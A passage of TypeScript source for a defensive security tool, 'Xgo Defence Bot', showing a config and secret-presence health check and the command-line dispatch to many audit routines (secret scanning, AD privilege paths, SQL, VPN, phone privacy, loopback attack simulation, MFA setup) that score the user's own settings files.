    checks.push({ name: "Config", ok: false,
      detail: "config.json not created yet — run first-time setup (--init)" });
  } else {
    try {
      const result = validateConfig(JSON.parse(read("config.json")));
      checks.push({ name: "Config", ok: result.errors.length === 0,
        detail: result.errors.length === 0
          ? `config.json valid (${result.warnings.length} warning(s))`
          : `config.json has ${result.errors.length} error(s) — fix before starting` });
    } catch {
      checks.push({ name: "Config", ok: false,
        detail: "config.json is not valid JSON — fix it or re-run --init" });
    }
  }
  const secretNames = ["AAA_KEY", "LOG_KEY", "MFA_SECRET", "KILL_SWITCH_KEY",
    "TWO_FACTOR_KEY", "MILITARY_COMMAND_KEY"];
  const present = secretNames.filter((n) => typeof env[n] === "string" && env[n].length > 0);
  checks.push({ name: "Secret keys", ok: true,
    detail: present.length
      ? `${present.length} secret key(s) present in environment (values never shown)`
      : "no secret keys set yet — set them in the environment, never in code" });
  return { ok: checks.every((c) => c.ok), platform, checks };
}

if (process.argv[1]?.endsWith("defence-bot.ts")) {
  if (process.argv.includes("--init")) {
    for (const [name, text] of [["config.json", CONFIG_TEMPLATE], ["vpn-setup.sh", VPN_SCRIPT]]) {
      try { writeFileSync(name, text, { flag: "wx" }); console.log("Created " + name); }
      catch { console.log(name + " already exists or cannot be written; left alone"); }
    }
  } else if (process.argv.includes("--scan-secrets")) {
    // Gitleaks-style scan of your OWN files before commit/publish.
    // Redacted findings only; exit code 1 when anything is found.
    const files = process.argv.slice(process.argv.indexOf("--scan-secrets") + 1)
      .filter((arg) => !arg.startsWith("--"));
    if (!files.length) {
      console.log("Usage: defence-bot.ts --scan-secrets <file...>");
      process.exitCode = 2;
    }
    let found = 0;
    for (const file of files) {
      try {
        const result = scanForSecrets(readFileSync(file, "utf8"), { path: file });
        for (const finding of result.findings) {
          found++;
          console.log(`${file}:${finding.line} ${finding.type} ` +
            `hash:${finding.hash} fingerprint:${finding.fingerprint}`);
        }
      } catch (e: any) {
        console.log(`${file}: could not read (${e.message})`);
        process.exitCode = 2;
      }
    }
    console.log(found ? `${found} possible secret(s) found — rotate, remove, then baseline only false positives`
      : "No secrets found");
    if (found) process.exitCode = 1;
  } else if (process.argv.includes("--audit-files")) {
    // Gitrob-style audit of your OWN repo file list before publishing.
    const files = process.argv.slice(process.argv.indexOf("--audit-files") + 1)
      .filter((arg) => !arg.startsWith("--"));
    const result = auditSensitiveFiles(files);
    for (const finding of result.findings) {
      console.log(`${finding.severity.toUpperCase()} ${finding.path} — ${finding.reason}`);
    }
    console.log(result.ok ? "No sensitive files found"
      : `${result.findings.length} sensitive file(s) — remove/rotate before publishing`);
    if (!result.ok) process.exitCode = 1;
  } else if (process.argv.includes("--audit-ad-graph")) {
    // Audit a BloodHound-style graph export of YOUR OWN directory.
    // Hashed names only; exit code 1 when a path to Tier 0 is found.
    const file = process.argv[process.argv.indexOf("--audit-ad-graph") + 1];
    if (!file) {
      console.log("Usage: defence-bot.ts --audit-ad-graph <graph.json>");
      process.exitCode = 2;
    } else {
      try {
        const result = auditAdPrivilegePaths(
          JSON.parse(readFileSync(file, "utf8")));
        console.log(`Nodes ${result.nodeCount}, edges ${result.edgeCount}, ` +
          `Tier 0 objects ${result.tier0Count}, risk score ${result.score}/100`);
        for (const path of result.paths) {
          console.log(`${path.severity.toUpperCase()} ${path.fromHash} -> ` +
            `${path.toHash} in ${path.hops} hop(s): ${path.edges.join(" -> ")}`);
          for (const fix of path.fixes) console.log("  fix: " + fix);
        }
        for (const finding of result.findings) {
          console.log(`${finding.severity.toUpperCase()} ${finding.reason} — ${finding.fix}`);
        }
        console.log(result.ok ? "No privilege path to Tier 0 found"
          : "Privilege paths found — fix the edges above, then re-audit");
        if (!result.ok) process.exitCode = 1;
      } catch (e: any) {
        console.log(`Could not audit graph (${e.message})`);
        process.exitCode = 2;
      }
    }
  } else if (process.argv.includes("--audit-exposure")) {
    // Audit an exposure inventory of YOUR OWN systems (text/JSON file).
    const file = process.argv[process.argv.indexOf("--audit-exposure") + 1];
    if (!file) {
      console.log("Usage: defence-bot.ts --audit-exposure <inventory.txt|json>");
      process.exitCode = 2;
    } else {
      try {
        const result = auditExploitExposure(readFileSync(file, "utf8"));
        console.log(`Exploit-exposure risk score ${result.score}/100`);
        for (const finding of result.findings) {
          console.log(`${finding.severity.toUpperCase()} ${finding.reason} — ${finding.fix}`);
        }
        console.log(result.ok ? "No critical/high exploit exposure found"
          : "Exploit exposure found — fix the items above, then re-audit");
        if (!result.ok) process.exitCode = 1;
      } catch (e: any) {
        console.log(`Could not audit exposure (${e.message})`);
        process.exitCode = 2;
      }
    }
  } else if (process.argv.includes("--audit-sql")) {
    // Audit database-hardening settings of YOUR OWN app (text/JSON file,
    // never credentials or connection strings with passwords).
    const file = process.argv[process.argv.indexOf("--audit-sql") + 1];
    if (!file) {
      console.log("Usage: defence-bot.ts --audit-sql <settings.txt|json>");
      process.exitCode = 2;
    } else {
      try {
        const result = auditSqlHardening(readFileSync(file, "utf8"));
        console.log(`SQL-hardening risk score ${result.score}/100`);
        for (const finding of result.findings) {
          console.log(`${finding.severity.toUpperCase()} ${finding.reason} — ${finding.fix}`);
        }
        console.log(result.ok ? "No critical/high SQL hardening gaps found"
          : "SQL hardening gaps found — fix the items above, then re-audit");
        if (!result.ok) process.exitCode = 1;
      } catch (e: any) {
        console.log(`Could not audit SQL hardening (${e.message})`);
        process.exitCode = 2;
      }
    }
  } else if (process.argv.includes("--audit-phone-privacy")) {
    // Audit phone-privacy settings of YOUR OWN site/accounts (text/JSON
    // file, never real phone numbers or credentials).
    const file = process.argv[process.argv.indexOf("--audit-phone-privacy") + 1];
    if (!file) {
      console.log("Usage: defence-bot.ts --audit-phone-privacy <settings.txt|json>");
      process.exitCode = 2;
    } else {
      try {
        const result = auditPhonePrivacy(readFileSync(file, "utf8"));
        console.log(`Phone-privacy risk score ${result.score}/100`);
        for (const finding of result.findings) {
          console.log(`${finding.severity.toUpperCase()} ${finding.reason} — ${finding.fix}`);
        }
        console.log(result.ok ? "No critical/high phone-privacy exposure found"
          : "Phone-privacy exposure found — fix the items above, then re-audit");
        if (!result.ok) process.exitCode = 1;
      } catch (e: any) {
        console.log(`Could not audit phone privacy (${e.message})`);
        process.exitCode = 2;
      }
    }
  } else if (process.argv.includes("--audit-subdomains")) {
    // Audit subdomain hygiene of YOUR OWN domains (text/JSON file,
    // never credentials).
    const file = process.argv[process.argv.indexOf("--audit-subdomains") + 1];
    if (!file) {
      console.log("Usage: defence-bot.ts --audit-subdomains <settings.txt|json>");
      process.exitCode = 2;
    } else {
      try {
        const result = auditSubdomainHygiene(readFileSync(file, "utf8"));
        console.log(`Subdomain-hygiene risk score ${result.score}/100`);
        for (const finding of result.findings) {
          console.log(`${finding.severity.toUpperCase()} ${finding.reason} — ${finding.fix}`);
        }
        console.log(result.ok ? "No critical/high subdomain exposure found"
          : "Subdomain exposure found — fix the items above, then re-audit");
        if (!result.ok) process.exitCode = 1;
      } catch (e: any) {
        console.log(`Could not audit subdomains (${e.message})`);
        process.exitCode = 2;
      }
    }
  } else if (process.argv.includes("--audit-attack-surface")) {
    const file = process.argv[process.argv.indexOf("--audit-attack-surface") + 1];
    if (!file) {
      console.log("Usage: defence-bot.ts --audit-attack-surface <settings.txt|json>");
      process.exitCode = 2;
    } else {
      try {
        const result = auditAttackSurface(readFileSync(file, "utf8"));
        console.log(`Attack-surface risk score ${result.score}/100`);
        for (const finding of result.findings) {
          console.log(`${finding.severity.toUpperCase()} ${finding.reason} — ${finding.fix}`);
        }
        console.log(result.ok ? "No critical/high attack-surface exposure found"
          : "Attack-surface exposure found — fix the items above, then re-audit");
        if (!result.ok) process.exitCode = 1;
      } catch (e: any) {
        console.log(`Could not audit attack surface (${e.message})`);
        process.exitCode = 2;
      }
    }
  } else if (process.argv.includes("--audit-malware-lab")) {
    const file = process.argv[process.argv.indexOf("--audit-malware-lab") + 1];
    if (!file) {
      console.log("Usage: defence-bot.ts --audit-malware-lab <settings.txt|json>");
      process.exitCode = 2;
    } else {
      try {
        const result = auditMalwareLab(readFileSync(file, "utf8"));
        console.log(`Malware-lab risk score ${result.score}/100`);
        for (const finding of result.findings) {
          console.log(`${finding.severity.toUpperCase()} ${finding.reason} — ${finding.fix}`);
        }
        console.log(result.ok ? "No critical/high malware-lab exposure found"
          : "Malware-lab exposure found — fix the items above, then re-audit");
        if (!result.ok) process.exitCode = 1;
      } catch (e: any) {
        console.log(`Could not audit malware lab (${e.message})`);
        process.exitCode = 2;
      }
    }
  } else if (process.argv.includes("--static-scan")) {
    // Static scan of YOUR OWN file: indicators only, never executed.
    const file = process.argv[process.argv.indexOf("--static-scan") + 1];
    if (!file) {
      console.log("Usage: defence-bot.ts --static-scan <file>");
      process.exitCode = 2;
    } else {
      try {
        const result = analyzeStaticCode(readFileSync(file, "utf8"));
        console.log(`Static verdict ${result.verdict} (score ${result.score}/100)`);
        for (const indicator of result.indicators) console.log("  - " + indicator);
        console.log(result.verdict === "clean"
          ? "No static indicators — not proof of safety; hash + AV/EDR too"
          : "Indicators found — quarantine, hash, AV/EDR, isolated analysis only");
        if (result.verdict !== "clean") process.exitCode = 1;
      } catch (e: any) {
        console.log(`Could not static-scan (${e.message})`);
        process.exitCode = 2;
      }
    }
  } else if (process.argv.includes("--audit-static-analysis")) {
    const file = process.argv[process.argv.indexOf("--audit-static-analysis") + 1];
    if (!file) {
      console.log("Usage: defence-bot.ts --audit-static-analysis <settings.txt|json>");
      process.exitCode = 2;
    } else {
      try {
        const result = auditStaticAnalysis(readFileSync(file, "utf8"));
        console.log(`Static-analysis risk score ${result.score}/100`);
        for (const finding of result.findings) {
          console.log(`${finding.severity.toUpperCase()} ${finding.reason} — ${finding.fix}`);
        }
        console.log(result.ok ? "No critical/high static-analysis exposure found"
          : "Static-analysis exposure found — fix the items above, then re-audit");
        if (!result.ok) process.exitCode = 1;
      } catch (e: any) {
        console.log(`Could not audit static analysis (${e.message})`);
        process.exitCode = 2;
      }
    }
  } else if (process.argv.includes("--audit-scam-defence")) {
    const file = process.argv[process.argv.indexOf("--audit-scam-defence") + 1];
    if (!file) {
      console.log("Usage: defence-bot.ts --audit-scam-defence <settings.txt|json>");
      process.exitCode = 2;
    } else {
      try {
        const result = auditScamDefence(readFileSync(file, "utf8"));
        console.log(`Scam-defence risk score ${result.score}/100`);
        for (const finding of result.findings) {
          console.log(`${finding.severity.toUpperCase()} ${finding.reason} — ${finding.fix}`);
        }
        console.log(result.ok ? "No critical/high scam exposure found"
          : "Scam exposure found — fix the items above, then re-audit");
        if (!result.ok) process.exitCode = 1;
      } catch (e: any) {
        console.log(`Could not audit scam defence (${e.message})`);
        process.exitCode = 2;
      }
    }
  } else if (process.argv.includes("--audit-video-tools")) {
    const file = process.argv[process.argv.indexOf("--audit-video-tools") + 1];
    if (!file) {
      console.log("Usage: defence-bot.ts --audit-video-tools <settings.txt|json>");
      process.exitCode = 2;
    } else {
      try {
        const result = auditVideoToolsDefence(readFileSync(file, "utf8"));
        console.log(`Video-tools risk score ${result.score}/100`);
        for (const finding of result.findings) {
          console.log(`${finding.severity.toUpperCase()} ${finding.reason} — ${finding.fix}`);
        }
        console.log(result.ok ? "No critical/high video-tools exposure found"
          : "Video-tools exposure found — fix the items above, then re-audit");
        if (!result.ok) process.exitCode = 1;
      } catch (e: any) {
        console.log(`Could not audit video tools (${e.message})`);
        process.exitCode = 2;
      }
    }
  } else if (process.argv.includes("--audit-vpn")) {
    // Audit YOUR OWN VPN settings (text/JSON file, never private keys).
    const file = process.argv[process.argv.indexOf("--audit-vpn") + 1];
    if (!file) {
      console.log("Usage: defence-bot.ts --audit-vpn <settings.txt|json>");
      process.exitCode = 2;
    } else {
      try {
        const result = auditVpnSettings(readFileSync(file, "utf8"));
        console.log(`VPN risk score ${result.score}/100`);
        for (const finding of result.findings) {
          console.log(`${finding.severity.toUpperCase()} ${finding.reason} — ${finding.fix}`);
        }
        console.log(result.ok ? "No critical/high VPN gaps found"
          : "VPN gaps found — fix the items above, then re-audit");
        if (!result.ok) process.exitCode = 1;
      } catch (e: any) {
        console.log(`Could not audit VPN settings (${e.message})`);
        process.exitCode = 2;
      }
    }
  } else if (process.argv.includes("--audit-dropbox")) {
    // Audit YOUR OWN Dropbox/cloud settings (text/JSON, never tokens).
    const file = process.argv[process.argv.indexOf("--audit-dropbox") + 1];
    if (!file) {
      console.log("Usage: defence-bot.ts --audit-dropbox <settings.txt|json>");
      process.exitCode = 2;
    } else {
      try {
        const result = auditDropboxSettings(readFileSync(file, "utf8"));
        console.log(`Dropbox risk score ${result.score}/100`);
        for (const finding of result.findings) {
          console.log(`${finding.severity.toUpperCase()} ${finding.reason} — ${finding.fix}`);
        }
        console.log(result.ok ? "No critical/high Dropbox gaps found"
          : "Dropbox gaps found — fix the items above, then re-audit");
        if (!result.ok) process.exitCode = 1;
      } catch (e: any) {
        console.log(`Could not audit Dropbox settings (${e.message})`);
        process.exitCode = 2;
      }
    }
  } else if (process.argv.includes("--audit-whatsapp")) {
    const file = process.argv[process.argv.indexOf("--audit-whatsapp") + 1];
    if (!file) {
      console.log("Usage: defence-bot.ts --audit-whatsapp <settings.txt|json>");
      process.exitCode = 2;
    } else {
      try {
        const result = auditWhatsAppSecurity(readFileSync(file, "utf8"));
        console.log(`WhatsApp risk score ${result.score}/100`);
        for (const finding of result.findings) {
          console.log(`${finding.severity.toUpperCase()} ${finding.reason} — ${finding.fix}`);
        }
        console.log(result.ok ? "No critical/high WhatsApp exposure found"
          : "WhatsApp exposure found — fix the items above, then re-audit");
        if (!result.ok) process.exitCode = 1;
      } catch (e: any) {
        console.log(`Could not audit WhatsApp security (${e.message})`);
        process.exitCode = 2;
      }
    }
  } else if (process.argv.includes("--audit-defence-tools")) {
    const file = process.argv[process.argv.indexOf("--audit-defence-tools") + 1];
    if (!file) {
      console.log("Usage: defence-bot.ts --audit-defence-tools <settings.txt|json>");
      process.exitCode = 2;
    } else {
      try {
        const result = auditDefenceTools(readFileSync(file, "utf8"));
        console.log(`Defence-tools risk score ${result.score}/100`);
        for (const finding of result.findings) {
          console.log(`${finding.severity.toUpperCase()} ${finding.reason} — ${finding.fix}`);
        }
        console.log(result.ok ? "No critical/high defence-tools exposure found"
          : "Defence-tools exposure found — fix the items above, then re-audit");
        if (!result.ok) process.exitCode = 1;
      } catch (e: any) {
        console.log(`Could not audit defence tools (${e.message})`);
        process.exitCode = 2;
      }
    }
  } else if (process.argv.includes("--audit-user-privacy")) {
    const file = process.argv[process.argv.indexOf("--audit-user-privacy") + 1];
    if (!file) {
      console.log("Usage: defence-bot.ts --audit-user-privacy <settings.txt|json>");
      process.exitCode = 2;
    } else {
      try {
        const result = auditUserPrivacy(readFileSync(file, "utf8"));
        console.log(`User privacy risk score ${result.score}/100`);
        for (const finding of result.findings) {
          console.log(`${finding.severity.toUpperCase()} ${finding.reason} — ${finding.fix}`);
        }
        console.log(result.ok ? "No critical/high user privacy exposure found"
          : "User privacy exposure found — fix the items above, then re-audit");
        if (!result.ok) process.exitCode = 1;
      } catch (e: any) {
        console.log(`Could not audit user privacy (${e.message})`);
        process.exitCode = 2;
      }
    }
  } else if (process.argv.includes("--audit-agent-swarm")) {
    const file = process.argv[process.argv.indexOf("--audit-agent-swarm") + 1];
    if (!file) {
      console.log("Usage: defence-bot.ts --audit-agent-swarm <settings.txt|json>");
      process.exitCode = 2;
    } else {
      try {
        const result = auditAgentSwarmDefence(readFileSync(file, "utf8"));
        console.log(`Agent swarm risk score ${result.score}/100`);
        for (const finding of result.findings) {
          console.log(`${finding.severity.toUpperCase()} ${finding.reason} — ${finding.fix}`);
        }
        console.log(result.ok ? "No critical/high agent swarm exposure found"
          : "Agent swarm exposure found — fix the items above, then re-audit");
        if (!result.ok) process.exitCode = 1;
      } catch (e: any) {
        console.log(`Could not audit agent swarm defence (${e.message})`);
        process.exitCode = 2;
      }
    }
  } else if (process.argv.includes("--audit-user-access-agents")) {
    const file = process.argv[process.argv.indexOf("--audit-user-access-agents") + 1];
    if (!file) {
      console.log("Usage: defence-bot.ts --audit-user-access-agents <settings.txt|json>");
      process.exitCode = 2;
    } else {
      try {
        const result = auditUserAccessAgents(readFileSync(file, "utf8"));
        console.log(`User-access agent risk score ${result.score}/100`);
        for (const finding of result.findings) {
          console.log(`${finding.severity.toUpperCase()} ${finding.reason} — ${finding.fix}`);
        }
        console.log(result.ok ? "No critical/high user-access agent exposure found"
          : "User-access agent exposure found — fix the items above, then re-audit");
        if (!result.ok) process.exitCode = 1;
      } catch (e: any) {
        console.log(`Could not audit user-access agents (${e.message})`);
        process.exitCode = 2;
      }
    }
  } else if (process.argv.includes("--audit-mobile-compromise")) {
    const file = process.argv[process.argv.indexOf("--audit-mobile-compromise") + 1];
    if (!file) {
      console.log("Usage: defence-bot.ts --audit-mobile-compromise <settings.txt|json>");
      process.exitCode = 2;
    } else {
      try {
        const result = auditMobileCompromise(readFileSync(file, "utf8"));
        console.log(`Mobile compromise risk score ${result.score}/100`);
        for (const finding of result.findings) {
          console.log(`${finding.severity.toUpperCase()} ${finding.reason} — ${finding.fix}`);
        }
        console.log(result.ok ? "No critical/high mobile compromise exposure found"
          : "Mobile compromise exposure found — fix the items above, then re-audit");
        if (!result.ok) process.exitCode = 1;
      } catch (e: any) {
        console.log(`Could not audit mobile compromise (${e.message})`);
        process.exitCode = 2;
      }
    }
  } else if (process.argv.includes("--audit-deep-hlr")) {
    const file = process.argv[process.argv.indexOf("--audit-deep-hlr") + 1];
    if (!file) {
      console.log("Usage: defence-bot.ts --audit-deep-hlr <settings.txt|json>");
      process.exitCode = 2;
    } else {
      try {
        const result = auditDeepHlrPrivacy(readFileSync(file, "utf8"));
        console.log(`Deep-HLR phone privacy risk score ${result.score}/100`);
        for (const finding of result.findings) {
          console.log(`${finding.severity.toUpperCase()} ${finding.reason} — ${finding.fix}`);
        }
        console.log(result.ok ? "No critical/high Deep-HLR phone privacy exposure found"
          : "Deep-HLR phone privacy exposure found — fix the items above, then re-audit");
        if (!result.ok) process.exitCode = 1;
      } catch (e: any) {
        console.log(`Could not audit Deep-HLR privacy (${e.message})`);
        process.exitCode = 2;
      }
    }
  } else if (process.argv.includes("--audit-anon-eye")) {
    const file = process.argv[process.argv.indexOf("--audit-anon-eye") + 1];
    if (!file) {
      console.log("Usage: defence-bot.ts --audit-anon-eye <settings.txt|json>");
      process.exitCode = 2;
    } else {
      try {
        const result = auditAnonEyePrivacy(readFileSync(file, "utf8"));
        console.log(`Anon Eye Tor/IP/DNS privacy risk score ${result.score}/100`);
        for (const finding of result.findings) {
          console.log(`${finding.severity.toUpperCase()} ${finding.reason} — ${finding.fix}`);
        }
        console.log(result.ok ? "No critical/high Anon Eye Tor/IP/DNS exposure found"
          : "Anon Eye Tor/IP/DNS exposure found — fix the items above, then re-audit");
        if (!result.ok) process.exitCode = 1;
      } catch (e: any) {
        console.log(`Could not audit Anon Eye privacy (${e.message})`);
        process.exitCode = 2;
      }
    }
  } else if (process.argv.includes("--audit-artex")) {
    const file = process.argv[process.argv.indexOf("--audit-artex") + 1];
    if (!file) {
      console.log("Usage: defence-bot.ts --audit-artex <settings.txt|json>");
      process.exitCode = 2;
    } else {
      try {
        const result = auditArtexDefence(readFileSync(file, "utf8"));
        console.log(`ARTEX autonomous AI-hacking risk score ${result.score}/100`);
        for (const finding of result.findings) {
          console.log(`${finding.severity.toUpperCase()} ${finding.reason} — ${finding.fix}`);
        }
        console.log(result.ok ? "No critical/high ARTEX exposure found"
          : "ARTEX exposure found — fix the items above, then re-audit");
        if (!result.ok) process.exitCode = 1;
      } catch (e: any) {
        console.log(`Could not audit ARTEX defence (${e.message})`);
        process.exitCode = 2;
      }
    }
  } else if (process.argv.includes("--audit-military")) {
    const file = process.argv[process.argv.indexOf("--audit-military") + 1];
    if (!file) {
      console.log("Usage: defence-bot.ts --audit-military <settings.txt|json>");
      process.exitCode = 2;
    } else {
      try {
        const result = auditMilitaryDefence(readFileSync(file, "utf8"));
        console.log(`Military-style command defence risk score ${result.score}/100`);
        for (const finding of result.findings) {
          console.log(`${finding.severity.toUpperCase()} ${finding.reason} — ${finding.fix}`);
        }
        console.log(result.ok ? "No critical/high military-style command exposure found"
          : "Military-style command exposure found — fix the items above, then re-audit");
        if (!result.ok) process.exitCode = 1;
      } catch (e: any) {
        console.log(`Could not audit military-style command defence (${e.message})`);
        process.exitCode = 2;
      }
    }
  } else if (process.argv.includes("--audit-eagle-osint")) {
    const file = process.argv[process.argv.indexOf("--audit-eagle-osint") + 1];
    if (!file) {
      console.log("Usage: defence-bot.ts --audit-eagle-osint <settings.txt|json>");
      process.exitCode = 2;
    } else {
      try {
        const result = auditEagleOsintDefence(readFileSync(file, "utf8"));
        console.log(`Eagle OSINT one-seed dossier risk score ${result.score}/100`);
        for (const finding of result.findings) {
          console.log(`${finding.severity.toUpperCase()} ${finding.reason} — ${finding.fix}`);
        }
        console.log(result.ok ? "No critical/high Eagle OSINT exposure found"
          : "Eagle OSINT exposure found — fix the items above, then re-audit");
        if (!result.ok) process.exitCode = 1;
      } catch (e: any) {
        console.log(`Could not audit Eagle OSINT defence (${e.message})`);
        process.exitCode = 2;
      }
    }
  } else if (process.argv.includes("--audit-antimalware")) {
    const file = process.argv[process.argv.indexOf("--audit-antimalware") + 1];
    if (!file) {
      console.log("Usage: defence-bot.ts --audit-antimalware <settings.txt|json>");
      process.exitCode = 2;
    } else {
      try {
        const result = auditAntiMalwareDefence(readFileSync(file, "utf8"));
        console.log(`Anti-malware program defence risk score ${result.score}/100`);
        for (const finding of result.findings) {
          console.log(`${finding.severity.toUpperCase()} ${finding.reason} — ${finding.fix}`);
        }
        console.log(result.ok ? "No critical/high anti-malware exposure found"
          : "Anti-malware exposure found — fix the items above, then re-audit");
        if (!result.ok) process.exitCode = 1;
      } catch (e: any) {
        console.log(`Could not audit anti-malware defence (${e.message})`);
        process.exitCode = 2;
      }
    }
  } else if (process.argv.includes("--audit-flipper") ||
      process.argv.includes("--audit-firewall-settings")) {
    const flipper = process.argv.includes("--audit-flipper");
    const flag = flipper ? "--audit-flipper" : "--audit-firewall-settings";
    const file = process.argv[process.argv.indexOf(flag) + 1];
    if (!file) {
      console.log(`Usage: defence-bot.ts ${flag} <settings.txt|json>`);
      process.exitCode = 2;
    } else {
      try {
        const result = flipper
          ? auditFlipperDefence(readFileSync(file, "utf8"))
          : auditFirewallSettings(readFileSync(file, "utf8"));
        console.log(`${flipper ? "Flipper/wardriving" : "Firewall settings"} risk score ${result.score}/100`);
        for (const finding of result.findings) {
          console.log(`${finding.severity.toUpperCase()} ${finding.reason} — ${finding.fix}`);
        }
        console.log(result.ok ? "No critical/high exposure found"
          : "Exposure found — fix the items above, then re-audit");
        if (!result.ok) process.exitCode = 1;
      } catch (e: any) {
        console.log(`Could not audit (${e.message})`);
        process.exitCode = 2;
      }
    }
  } else if (process.argv.includes("--simulate-attacks")) {
    // Safe false-attack self-test: synthetic attacks against a throwaway
    // loopback copy of this bot only. Nothing leaves this machine.
    simulateFalseAttacks().then((report) => {
      console.log("Xgo Defence Bot — simulated false-attack test");
      console.log("Loopback only (127.0.0.1), synthetic payloads, fresh bot per case.\n");
      for (const r of report.results) {
        console.log(`${r.pass ? "PASS" : "FAIL"}  ${r.kind === "attack" ? "attack " : "normal "} ` +
          `${r.name} — HTTP ${r.status} (${r.note})`);
      }
      console.log(`\nAttacks blocked: ${report.attacksBlocked}/${report.attacks}`);
      console.log(`Normal traffic allowed: ${report.normalAllowed}/${report.normal}` +
        (report.falsePositives.length
          ? ` — false positives: ${report.falsePositives.join(", ")}` : " — no false positives"));
      if (report.missed.length)
        console.log(`MISSED (not blocked): ${report.missed.join(", ")}`);
      console.log(report.ok
        ? "Result: every simulated attack was blocked and normal traffic passed."
        : "Result: gaps found above — fix, then re-run.");
      console.log("Honest limit: simulated attacks only. This does not prove " +
        "nobody can attack a real deployment; keep the bot updated, use " +
        "monitor mode first, and test on your own staging site.");
      if (!report.ok) process.exitCode = 1;
    }).catch((e: any) => {
      console.log(`Could not run false-attack simulation (${e.message})`);
      process.exitCode = 2;
    });
  } else if (process.argv.includes("--doctor")) {
    const report = softwareDoctor();
    console.log("Xgo Defence Bot — software health check (doctor)");
    for (const c of report.checks)
      console.log(`${c.ok ? "PASS" : "FIX "}  ${c.name}: ${c.detail}`);
    console.log(report.ok
      ? "Result: software is ready. Start in monitor mode first."
      : "Result: fix the items above, then run the doctor again.");
    if (!report.ok) process.exitCode = 1;
  } else if (process.argv.includes("--2fa-setup")) {
    // One-time recovery codes for the owner MFA gate. Codes are shown once
    // here; only their hashes go in the environment. Store codes offline.
    const { codes, hashes } = generateRecoveryCodes(8);
    console.log("Recovery codes (store offline, each works once):");
    for (const code of codes) console.log("  " + code);
    console.log("MFA_RECOVERY_HASHES=" + hashes.join(","));
    console.log("Also set TWO_FACTOR_KEY (32+ random chars) if twoFactor.userPaths is used.");
    console.log("Email codes: set twoFactor.emailCodes.enabled=true plus " +
      "EMAIL_2FA_TO, EMAIL_2FA_WEBHOOK_URL and EMAIL_2FA_WEBHOOK_KEY in the environment.");
  } else if (process.argv.includes("--mfa-setup")) {
    const secret = [...randomBytes(32)].map((b) => "ABCDEFGHIJKLMNOPQRSTUVWXYZ234567"[b & 31]).join("");
    console.log("MFA_SECRET=" + secret + "\nAdd it to your authenticator app as a time-based key.");
  } else {
    startBot(JSON.parse(readFileSync("config.json", "utf8")));
  }
}
